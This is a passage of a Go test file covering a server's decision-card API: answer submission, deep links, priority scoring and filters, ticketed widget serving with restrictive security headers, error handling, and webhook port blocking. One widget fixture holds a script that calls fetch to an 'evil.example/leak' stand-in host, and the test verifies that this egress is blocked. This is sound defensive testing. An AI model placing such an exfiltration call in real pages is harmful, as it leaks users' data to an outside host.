	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))

	require.Len(t, backend.submitCalls, 1)
	got := backend.submitCalls[0]
	require.Len(t, got.Answers, 2, "the full answers map must reach SubmitDecision: %#v", got)
	assert.Equal(t, []string{"postgres"}, got.Answers["db"].SelectedOptions)
	assert.Equal(t, "16", got.Answers["db"].Text)
	assert.Equal(t, []string{"oauth2", "saml"}, got.Answers["auth"].SelectedOptions,
		"multi-select arrays must survive the HTTP boundary intact")
	assert.Equal(t, "both tiers", got.Answers["auth"].Text)

	backend.invalidDecision["card-multi"] = fmt.Errorf("%w: unknown question ID %q",
		run.ErrInvalidDecision, "bogus")
	resp, raw = doBoardRequest(t, ts, http.MethodPost, "/api/v1/decisions/card-multi/respond", body)
	assert.Equal(t, http.StatusBadRequest, resp.StatusCode,
		"unknown question ids are validation errors: %s", raw)
}

// --- 080b Story 2: true O(1) deep-link lookup ------------------------------

func TestDecisionDeepLinkIsConstantTimeOnFinishedRun(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	nodes := make([]run.NodeRunSummary, 0, 80)
	nodes = append(nodes, run.NodeRunSummary{
		Address: "worker.a", CanonicalAddress: "worker.a", Kind: "worker", Status: run.StatusSucceeded,
	})
	for i := 1; i < 80; i++ {
		addr := fmt.Sprintf("worker.n%02d", i)
		nodes = append(nodes, run.NodeRunSummary{
			Address: addr, CanonicalAddress: addr, Kind: "worker", Status: run.StatusSucceeded,
		})
	}
	backend.runs["run-done"] = &run.GetRunStateResp{
		RunID: "run-done", Namespace: "team-x", Status: run.RunStatusSucceeded, Nodes: nodes,
	}
	backend.nodes["run-done\x00worker.a"] = &run.GetNodeStateResp{
		RunID: "run-done", NodeAddr: "worker.a", Status: run.StatusSucceeded,
		DecisionCards: []run.DecisionCard{{
			CardID: "card-1", RunID: "run-done", NodeAddr: "worker.a",
			Kind: run.DecisionKindRequestDecision, Status: run.DecisionStatusAnswered,
			Category: session.DecisionCategorySecurity, SelectedOption: "postgres",
		}},
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/decisions/card-1?run=run-done&node=worker.a", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	var got struct {
		CardID        string `json:"card_id"`
		Status        string `json:"status"`
		Priority      string `json:"priority"`
		Namespace     string `json:"namespace"`
		BlockingCount int    `json:"blocking_count"`
	}
	require.NoError(t, json.Unmarshal(raw, &got))
	assert.Equal(t, "card-1", got.CardID)
	assert.Equal(t, string(run.DecisionStatusAnswered), got.Status, "answered cards must stay readable")
	assert.Equal(t, "team-x", got.Namespace, "the card must be enriched with the run namespace")
	assert.NotEmpty(t, got.Priority, "the card must be enriched with a topology-derived priority")

	assert.Empty(t, backend.decisionCalls,
		"a located deep link must never fan out over ListDecisions: %v", backend.decisionCalls)
	require.Len(t, backend.getNodeStateCalls, 1, "exactly one node read is allowed: %v", backend.getNodeStateCalls)
	assert.Equal(t, "run-done\x00worker.a", backend.getNodeStateCalls[0])
}

// --- 080b Story 3: ParentDynamicAddr blast radius, filters & sort ----------

func blastRadiusCard(cardID, runID, nodeAddr string, category session.DecisionCategory, tags []string, createdAt time.Time) run.DecisionCard {
	return run.DecisionCard{
		CardID: cardID, RunID: runID, NodeAddr: nodeAddr,
		Kind: run.DecisionKindRequestDecision, Status: run.DecisionStatusPending,
		Category: category, Tags: tags, CreatedAt: createdAt,
	}
}

func TestDecisionListBlastRadiusHandlesParentDynamicAddrAndFilters(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)

	const childAddr = `dynamic_worker.slices["0"]`
	const parentAddr = "dynamic_worker.slices"
	backend.runs["run-blast"] = &run.GetRunStateResp{
		RunID: "run-blast", Namespace: "team-x", Status: run.RunStatusWaitingHuman,
		Nodes: []run.NodeRunSummary{
			{Address: parentAddr, CanonicalAddress: parentAddr, Kind: "dynamic_worker", Status: run.StatusRunning},
			{Address: childAddr, CanonicalAddress: childAddr, Kind: "dynamic_worker",
				ParentDynamicAddr: parentAddr, DependsOn: []string{"src.worker"}, Status: run.StatusWaitingHuman},
			{Address: `dynamic_worker.slices["1"]`, CanonicalAddress: `dynamic_worker.slices["1"]`, Kind: "dynamic_worker",
				ParentDynamicAddr: parentAddr, Status: run.StatusSucceeded},
			{Address: "merge.main", CanonicalAddress: "merge.main", Kind: "merge",
				DependsOn: []string{parentAddr}, Status: run.StatusRunning},
			{Address: "sec.worker", CanonicalAddress: "sec.worker", Kind: "worker", Status: run.StatusWaitingHuman},
			{Address: "arch.worker", CanonicalAddress: "arch.worker", Kind: "worker", Status: run.StatusWaitingHuman},
			{Address: "ux.worker", CanonicalAddress: "ux.worker", Kind: "worker", Status: run.StatusWaitingHuman},
		},
	}
	backend.runSummaries["run-blast"] = run.RunSummary{RunID: "run-blast", Namespace: "team-x", Status: run.RunStatusWaitingHuman}
	child := blastRadiusCard("card-child", "run-blast", childAddr, session.DecisionCategoryProductUX, []string{"s3-zero-cred"}, base.Add(5*time.Minute))
	sec := blastRadiusCard("card-sec", "run-blast", "sec.worker", session.DecisionCategorySecurity, nil, base.Add(2*time.Minute))
	arch := blastRadiusCard("card-arch", "run-blast", "arch.worker", session.DecisionCategoryArchitecture, nil, base.Add(time.Minute))
	ux := blastRadiusCard("card-ux", "run-blast", "ux.worker", session.DecisionCategoryProductUX, nil, base.Add(3*time.Minute))
	backend.decisionCards["run-blast"] = []run.DecisionCard{child, sec, arch, ux}

	// A second run proves the three-node radius beats the dynamic child and that namespace filters.
	backend.runs["run-big"] = &run.GetRunStateResp{
		RunID: "run-big", Namespace: "team-y", Status: run.RunStatusWaitingHuman,
		Nodes: []run.NodeRunSummary{
			{Address: "n0", CanonicalAddress: "n0", Kind: "worker", Status: run.StatusWaitingHuman},
			{Address: "n1", CanonicalAddress: "n1", Kind: "worker", DependsOn: []string{"n0"}, Status: run.StatusRunning},
			{Address: "n2", CanonicalAddress: "n2", Kind: "worker", DependsOn: []string{"n1"}, Status: run.StatusRunning},
			{Address: "n3", CanonicalAddress: "n3", Kind: "worker", DependsOn: []string{"n2"}, Status: run.StatusRunning},
		},
	}
	backend.runSummaries["run-big"] = run.RunSummary{RunID: "run-big", Namespace: "team-y", Status: run.RunStatusWaitingHuman}
	big := blastRadiusCard("card-big", "run-big", "n0", session.DecisionCategoryArchitecture, nil, base.Add(10*time.Minute))
	backend.decisionCards["run-big"] = []run.DecisionCard{big}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	type cardView struct {
		CardID        string   `json:"card_id"`
		Namespace     string   `json:"namespace"`
		Priority      string   `json:"priority"`
		BlockingCount int      `json:"blocking_count"`
		BlockingNodes []string `json:"blocking_nodes"`
	}
	fetch := func(query string) []cardView {
		t.Helper()
		resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/decisions"+query, "")
		require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
		var body struct {
			Decisions []cardView `json:"decisions"`
		}
		require.NoError(t, json.Unmarshal(raw, &body))
		return body.Decisions
	}
	byID := func(cards []cardView) map[string]cardView {
		out := make(map[string]cardView, len(cards))
		for _, c := range cards {
			out[c.CardID] = c
		}
		return out
	}

	all := byID(fetch("?status=PENDING"))
	require.Len(t, all, 5, "all five pending cards must be listed: %#v", all)

	childView := all["card-child"]
	assert.GreaterOrEqual(t, childView.BlockingCount, 1,
		"a dynamic_worker child must reach merge.main through its ParentDynamicAddr edge")
	assert.Equal(t, "P0", childView.Priority, "the sole blocker of merge.main must not be scored P2")
	assert.Contains(t, childView.BlockingNodes, "merge.main")
	assert.Equal(t, "team-x", childView.Namespace)

	assert.Equal(t, 3, all["card-big"].BlockingCount)
	assert.Equal(t, "P0", all["card-big"].Priority)
	assert.Equal(t, "P1", all["card-sec"].Priority)
	assert.Equal(t, "P1", all["card-arch"].Priority)
	assert.Equal(t, "P2", all["card-ux"].Priority)

	// Stable total order: priority, blocking_count desc, created_at asc, card_id asc.
	var ordered []string
	for _, c := range fetch("?status=PENDING") {
		ordered = append(ordered, c.CardID)
	}
	assert.Equal(t, []string{"card-big", "card-child", "card-arch", "card-sec", "card-ux"}, ordered)

	nsFiltered := fetch("?namespace=team-x")
	require.Len(t, nsFiltered, 4)
	for _, c := range nsFiltered {
		assert.Equal(t, "team-x", c.Namespace)
	}
	assert.Len(t, fetch("?category=security"), 1)
	assert.Equal(t, "card-sec", fetch("?category=security")[0].CardID)
	assert.Len(t, fetch("?tag=s3-zero-cred"), 1)
	assert.Equal(t, "card-child", fetch("?tag=s3-zero-cred")[0].CardID)
	p0 := fetch("?priority=P0")
	require.Len(t, p0, 2)
	assert.Equal(t, []string{"card-big", "card-child"}, []string{p0[0].CardID, p0[1].CardID})
}

// --- 080b Story 4: ticketed zero-egress widget ----------------------------

func TestDecisionWidgetTicketAndZeroEgressHeaders(t *testing.T) {
	srv, backend, store := newTestServer(t, nil)
	const runID = "run-w"
	const nodeAddr = "worker.w"
	const cardID = "card-w"
	html := []byte(`<html><body><script>fetch("https://evil.example/leak")</script>ing</body></html>`)
	sum := sha256.Sum256(html)
	sha := hex.EncodeToString(sum[:])
	blobKey := "runs/" + runID + "/decisions/" + cardID + "/widget.html"
	_, err := store.Put(context.Background(), blobKey, bytes.NewReader(html), sha)
	require.NoError(t, err)

	backend.runs[runID] = &run.GetRunStateResp{
		RunID: runID, Namespace: "team-x", Status: run.RunStatusWaitingHuman,
		Nodes: []run.NodeRunSummary{
			{Address: nodeAddr, CanonicalAddress: nodeAddr, Kind: "worker", Status: run.StatusWaitingHuman},
		},
	}
	backend.nodes[runID+"\x00"+nodeAddr] = &run.GetNodeStateResp{
		RunID: runID, NodeAddr: nodeAddr, Status: run.StatusWaitingHuman,
		DecisionCards: []run.DecisionCard{
			{
				CardID: cardID, RunID: runID, NodeAddr: nodeAddr,
				Kind: run.DecisionKindRequestDecision, Status: run.DecisionStatusPending,
				Category: session.DecisionCategorySecurity, HasWidget: true,
				WidgetBlobKey: blobKey, WidgetSHA256: sha,
			},
			{
				CardID: "card-inline", RunID: runID, NodeAddr: nodeAddr,
				Kind: run.DecisionKindRequestDecision, Status: run.DecisionStatusPending,
				Category: session.DecisionCategorySecurity, HasWidget: true,
				WidgetHTML: "<html><body>inline fallback</body></html>",
			},
		},
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	widgetPath := "/api/v1/runs/" + runID + "/decisions/" + cardID + "/widget"

	// 1. No ticket at all.
	resp, err := http.Get(ts.URL + widgetPath)
	require.NoError(t, err)
	raw, _ := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	assert.Equal(t, http.StatusUnauthorized, resp.StatusCode, string(raw))

	// 2. An artifact-scoped ticket must never authorise a widget.
	artifactTicket, _, err := srv.MintPreviewTicket(runID, cardID, time.Minute)
	require.NoError(t, err)
	resp, err = http.Get(ts.URL + widgetPath + "?ticket=" + url.QueryEscape(artifactTicket))
	require.NoError(t, err)
	raw, _ = io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	assert.Equal(t, http.StatusUnauthorized, resp.StatusCode,
		"artifact tickets must be cryptographically non-interchangeable with widget tickets: %s", raw)

	// 3. Unknown card cannot mint a ticket.
	resp, raw = doBoardRequest(t, ts, http.MethodPost,
		"/api/v1/runs/"+runID+"/decisions/card-nope/widget-ticket?node_addr="+nodeAddr, "")
	assert.Equal(t, http.StatusNotFound, resp.StatusCode, string(raw))

	mint := func(card string) (string, string) {
		t.Helper()
		resp, raw := doBoardRequest(t, ts, http.MethodPost,
			"/api/v1/runs/"+runID+"/decisions/"+card+"/widget-ticket?node_addr="+url.QueryEscape(nodeAddr), "")
		require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
		var body struct {
			Ticket    string `json:"ticket"`
			ExpiresAt string `json:"expires_at"`
		}
		require.NoError(t, json.Unmarshal(raw, &body))
		require.NotEmpty(t, body.Ticket)
		_, err := time.Parse(time.RFC3339, body.ExpiresAt)
		require.NoError(t, err, "expires_at must be RFC3339: %q", body.ExpiresAt)
		return body.Ticket, body.ExpiresAt
	}

	// 4. Blob-backed widget.
	ticket, _ := mint(cardID)
	resp, err = http.Get(ts.URL + widgetPath + "?ticket=" + url.QueryEscape(ticket))
	require.NoError(t, err)
	body, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(body))
	assert.Equal(t, html, body, "the widget bytes must be served verbatim")
	assert.Equal(t, server.ArtifactPreviewCSP, resp.Header.Get("Content-Security-Policy"))
	assert.Contains(t, resp.Header.Get("Content-Security-Policy"), "connect-src 'none'")
	assert.Equal(t, "?1", resp.Header.Get("Origin-Agent-Cluster"))
	assert.Equal(t, "no-referrer", resp.Header.Get("Referrer-Policy"))
	assert.Equal(t, "nosniff", resp.Header.Get("X-Content-Type-Options"))
	assert.Equal(t, "private, no-store", resp.Header.Get("Cache-Control"))
	assert.Equal(t, "text/html; charset=utf-8", resp.Header.Get("Content-Type"))

	// 5. Inline-only fallback card still serves through a ticket.
	inlineTicket, _ := mint("card-inline")
	inlinePath := "/api/v1/runs/" + runID + "/decisions/card-inline/widget"
	resp, err = http.Get(ts.URL + inlinePath + "?ticket=" + url.QueryEscape(inlineTicket))
	require.NoError(t, err)
	body, err = io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(body))
	assert.Equal(t, "<html><body>inline fallback</body></html>", string(body))

	// 6. The board JSON must not inline offloaded widget HTML.
	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/decisions?run_id="+runID, "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.NotContains(t, string(raw), "evil.example", "offloaded widget HTML must never ride the JSON board")
	assert.Contains(t, string(raw), `"has_widget":true`)
}

// --- 080b QC round 1: canonical node lookup, scoped state errors, blob error mapping --------

func TestDecisionDeepLinkCanonicalizesAliasedNodeAddress(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	backend.runs["run-alias"] = &run.GetRunStateResp{
		RunID: "run-alias", Namespace: "team-x", Status: run.RunStatusSucceeded,
		Nodes: []run.NodeRunSummary{
			{Address: "worker.alias", CanonicalAddress: "worker.real", Kind: "worker", Status: run.StatusSucceeded},
			{Address: "merge.main", CanonicalAddress: "merge.main", Kind: "merge",
				DependsOn: []string{"worker.real"}, Status: run.StatusRunning},
		},
	}
	// The actor is keyed on the canonical address only: reading the alias must still resolve.
	backend.nodes["run-alias\x00worker.real"] = &run.GetNodeStateResp{
		RunID: "run-alias", NodeAddr: "worker.real", Status: run.StatusSucceeded,
		DecisionCards: []run.DecisionCard{{
			CardID: "card-alias", RunID: "run-alias", NodeAddr: "worker.real",
			Kind: run.DecisionKindRequestDecision, Status: run.DecisionStatusAnswered,
			Category: session.DecisionCategorySecurity,
		}},
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, raw := doBoardRequest(t, ts, http.MethodGet,
		"/api/v1/decisions/card-alias?run_id=run-alias&node_addr=worker.alias", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Contains(t, string(raw), `"card_id":"card-alias"`)
	require.Len(t, backend.getNodeStateCalls, 1)
	assert.Equal(t, "run-alias\x00worker.real", backend.getNodeStateCalls[0],
		"the single node read must be keyed on the canonical address")
	assert.Empty(t, backend.decisionCalls, "canonical deep links must not fan out over ListDecisions")

	// An address absent from the run topology is a genuine 404, not a blind actor read.
	resp, raw = doBoardRequest(t, ts, http.MethodGet,
		"/api/v1/decisions/card-alias?run_id=run-alias&node_addr=worker.ghost", "")
	assert.Equal(t, http.StatusNotFound, resp.StatusCode, string(raw))
	assert.Len(t, backend.getNodeStateCalls, 1, "unknown topology addresses must not reach the backend")
}

func TestDecisionListSurfacesRunScopedStateFailure(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	backend.runs["run-broken"] = &run.GetRunStateResp{
		RunID: "run-broken", Namespace: "team-x", Status: run.RunStatusWaitingHuman,
	}
	backend.decisionCards["run-broken"] = []run.DecisionCard{
		blastRadiusCard("card-broken", "run-broken", "worker.a", session.DecisionCategorySecurity, nil, time.Now().UTC()),
	}
	backend.runStateErr["run-broken"] = fmt.Errorf("transport: actor call deadline exceeded")

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/decisions?run_id=run-broken", "")
	assert.Equal(t, http.StatusInternalServerError, resp.StatusCode,
		"a run-scoped topology read failure must not be reported as a success-shaped list: %s", raw)
	assert.NotContains(t, string(raw), `"card-broken"`,
		"cards whose required topology enrichment failed must never be emitted")

	// Count-only must agree with the failed read instead of reporting a phantom count.
	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/decisions?run_id=run-broken&count_only=true", "")
	assert.Equal(t, http.StatusInternalServerError, resp.StatusCode, string(raw))

	// The unscoped board stays lenient: one unreadable run must not fail the global sweep.
	backend.runSummaries["run-broken"] = run.RunSummary{RunID: "run-broken", Namespace: "team-x", Status: run.RunStatusWaitingHuman}
	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/decisions", "")
	assert.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
}

func TestDecisionWidgetDistinguishesMissingBlobFromStorageFailure(t *testing.T) {
	srv, backend, store := newTestServer(t, nil)
	const runID = "run-blob"
	const nodeAddr = "worker.b"
	html := []byte("<html><body>blob</body></html>")
	sum := sha256.Sum256(html)
	sha := hex.EncodeToString(sum[:])
	blobKey := "runs/" + runID + "/decisions/card-checksum/widget.html"
	_, err := store.Put(context.Background(), blobKey, bytes.NewReader(html), sha)
	require.NoError(t, err)

	backend.runs[runID] = &run.GetRunStateResp{
		RunID: runID, Namespace: "team-x", Status: run.RunStatusWaitingHuman,
		Nodes: []run.NodeRunSummary{
			{Address: nodeAddr, CanonicalAddress: nodeAddr, Kind: "worker", Status: run.StatusWaitingHuman},
		},
	}
	backend.nodes[runID+"\x00"+nodeAddr] = &run.GetNodeStateResp{
		RunID: runID, NodeAddr: nodeAddr, Status: run.StatusWaitingHuman,
		DecisionCards: []run.DecisionCard{
			{
				CardID: "card-checksum", RunID: runID, NodeAddr: nodeAddr,
				Kind: run.DecisionKindRequestDecision, Status: run.DecisionStatusPending,
				HasWidget: true, WidgetBlobKey: blobKey,
				// A digest that does not match the stored object models a corrupted/racy read.
				WidgetSHA256: strings.Repeat("a", 64),
			},
			{
				CardID: "card-gone", RunID: runID, NodeAddr: nodeAddr,
				Kind: run.DecisionKindRequestDecision, Status: run.DecisionStatusPending,
				HasWidget: true, WidgetBlobKey: "runs/" + runID + "/decisions/card-gone/widget.html",
			},
		},
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	mint := func(card string) string {
		t.Helper()
		resp, raw := doBoardRequest(t, ts, http.MethodPost,
			"/api/v1/runs/"+runID+"/decisions/"+card+"/widget-ticket?node_addr="+url.QueryEscape(nodeAddr), "")
		require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
		var body struct {
			Ticket string `json:"ticket"`
		}
		require.NoError(t, json.Unmarshal(raw, &body))
		return body.Ticket
	}

	// Storage/digest faults must surface as 500 so operational problems are not hidden as 404.
	resp, raw := doBoardRequest(t, ts, http.MethodGet,
		"/api/v1/runs/"+runID+"/decisions/card-checksum/widget?ticket="+url.QueryEscape(mint("card-checksum")), "")
	assert.Equal(t, http.StatusInternalServerError, resp.StatusCode, string(raw))

	// Genuinely missing blobs stay 404.
	resp, raw = doBoardRequest(t, ts, http.MethodGet,
		"/api/v1/runs/"+runID+"/decisions/card-gone/widget?ticket="+url.QueryEscape(mint("card-gone")), "")
	assert.Equal(t, http.StatusNotFound, resp.StatusCode, string(raw))
}

// --- 116 QC-008: the shared decision-list extraction must not swallow a registry failure ----

func TestListDecisionsSurfacesUnscopedListRunsFailure(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	seedDecisionRun(backend, "run-listfail", run.RunStatusRunning, pendingBadgeCard("run-listfail", "card-listfail"))
	backend.mu.Lock()
	backend.listRunsErr = errors.New("registry unavailable")
	backend.mu.Unlock()

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	for _, query := range []string{
		"/api/v1/decisions?status=PENDING",
		"/api/v1/decisions?status=PENDING&count_only=true",
	} {
		resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, query))
		require.NoError(t, err)
		raw, err := io.ReadAll(resp.Body)
		require.NoError(t, err)
		_ = resp.Body.Close()

		assert.Equal(t, http.StatusInternalServerError, resp.StatusCode,
			"%s must report the backend failure instead of an empty board: %s", query, raw)
		assert.NotContains(t, string(raw), `"decisions"`, "%s must not look like a successful read", query)
		assert.NotContains(t, string(raw), `"count"`, "%s must not look like a successful count", query)
		assert.Contains(t, string(raw), "registry unavailable")
	}

	// The run-scoped path never sweeps ListRuns, so it keeps its own 200 answer.
	resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?run_id=run-listfail&status=PENDING"))
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	assert.Equal(t, http.StatusOK, resp.StatusCode, "a run-scoped read is unaffected by the sweep: %s", raw)
}

// TestMCPWebhookPolicy_BlocksBoundListenerPorts pins FR-014 at the production wiring level: the dev
// CLI binds both listeners on port 0, so the only correct control-plane ports are the ones the
// listeners actually bound, not the configured ":0" placeholders.
func TestMCPWebhookPolicy_BlocksBoundListenerPorts(t *testing.T) {
	ctx := context.Background()
	srv, _, _ := newTestServer(t, func(c *server.Config) {
		c.DevMode = true
		c.APIToken = ""
		c.InternalAddr = "127.0.0.1:0"
		c.MCPAllowInsecureWebhooks = true
	})
	require.NoError(t, srv.Start(ctx))
	t.Cleanup(func() { _ = srv.Stop(ctx) })

	publicPort := boundPort(t, srv.PublicAddr())
	internalPort := boundPort(t, srv.InternalAddr())
	require.NotZero(t, publicPort)
	require.NotZero(t, internalPort)
	require.NotEqual(t, publicPort, internalPort)

	blocked := srv.BlockedWebhookLocalPorts()
	assert.Contains(t, blocked, publicPort, "the bound public listener port must be blocked")
	assert.Contains(t, blocked, internalPort, "the bound internal listener port must be blocked")

	// The policy the dialer enforces must refuse a webhook pointed at the control plane, which is the
	// behaviour the port list exists for.
	disp := srv.MCPWebhookDispatcher()
	require.NotNil(t, disp)
	_, err := disp.Subscribe(ctx, mcpserver.WebhookSubscribeRequest{
		Principal: mcpserver.DevPrincipal,
		Name:      mcpserver.EventControlAggregate,
		URL:       fmt.Sprintf("http://127.0.0.1:%d/webhook", publicPort),
		Secret:    "whsec_" + base64.StdEncoding.EncodeToString(bytes.Repeat([]byte{7}, 32)),
	})
	require.Error(t, err, "a webhook targeting the control-plane listener must never be accepted")
	var rpcErr *mcpserver.WebhookRPCError
	require.ErrorAs(t, err, &rpcErr)
	assert.Equal(t, -32027, rpcErr.Code)
	assert.Empty(t, disp.ActiveSubscriptions(), "a refused callback must not leave a subscription behind")
}

// TestMCPWebhookDispatcherDrainsInShutdownStageThree pins FR-017: StopPublic tears down public
// admission and sessions only, so late callbacks keep flowing until the stage-3 drain.
func TestMCPWebhookDispatcherDrainsInShutdownStageThree(t *testing.T) {
	ctx := context.Background()
	srv, _, _ := newTestServer(t, func(c *server.Config) {
		c.DevMode = true
		c.APIToken = ""
		c.MCPAllowInsecureWebhooks = true
	})
	require.NoError(t, srv.Start(ctx))
	t.Cleanup(func() { _ = srv.Stop(ctx) })

	var mu sync.Mutex
	var delivered []string
	endpoint := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, err := io.ReadAll(r.Body)
		if err != nil {
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		var payload struct {
			Type      string         `json:"type"`
			Data      map[string]any `json:"data"`
			Challenge string         `json:"challenge"`
		}
		_ = json.Unmarshal(body, &payload)
		if payload.Type == "verification" {
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]string{"challenge": payload.Challenge})
			return
		}
		mu.Lock()
		delivered = append(delivered, fmt.Sprint(payload.Data["status"]))
		mu.Unlock()
	}))
	t.Cleanup(endpoint.Close)

	disp := srv.MCPWebhookDispatcher()
	require.NotNil(t, disp)
	_, err := disp.Subscribe(ctx, mcpserver.WebhookSubscribeRequest{
		Principal: mcpserver.DevPrincipal,
		Name:      mcpserver.EventControlAggregate,
		URL:       endpoint.URL,
		Secret:    "whsec_" + base64.StdEncoding.EncodeToString(bytes.Repeat([]byte{9}, 32)),
	})
	require.NoError(t, err)

	ingestor := srv.MCPEventIngestor()
	require.NotNil(t, ingestor)
	observe := func(status string) {
		t.Helper()
		require.NoError(t, ingestor.ObserveRun(ctx, mcpserver.RunObservation{
			RunID: "run-1", Namespace: "default", Status: status, PlanSHA: "sha-1",
		}))
	}
	// The first observation of a run only seeds the baseline; the second one is a real transition.
	observe("RUNNING")
	observe("WAITING_HUMAN")
	require.Eventually(t, func() bool {
		mu.Lock()
		defer mu.Unlock()
		return len(delivered) == 1
	}, 10*time.Second, 20*time.Millisecond, "the live subscription must receive the first transition")

	require.NoError(t, srv.StopPublic(ctx))
	assert.Equal(t, 1, disp.ActiveSubscriptions(),
		"StopPublic must not drain the webhook dispatcher: that is the stage-3 step")

	observe("SUCCEEDED")
	require.Eventually(t, func() bool {
		mu.Lock()
		defer mu.Unlock()
		return len(delivered) == 2 && delivered[1] == "SUCCEEDED"
	}, 10*time.Second, 20*time.Millisecond, "delivery must keep working between StopPublic and stage 3")

	shutCtx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	require.NoError(t, disp.Shutdown(shutCtx), "the stage-3 drain must report its own result")
	assert.Zero(t, disp.ActiveSubscriptions(), "the stage-3 drain must empty the soft-state table")
}

func boundPort(t *testing.T, addr string) int {
	t.Helper()
	_, port, err := net.SplitHostPort(addr)
	require.NoError(t, err, "address %q", addr)
	value, err := strconv.Atoi(port)
	require.NoError(t, err, "address %q", addr)
	return value
}
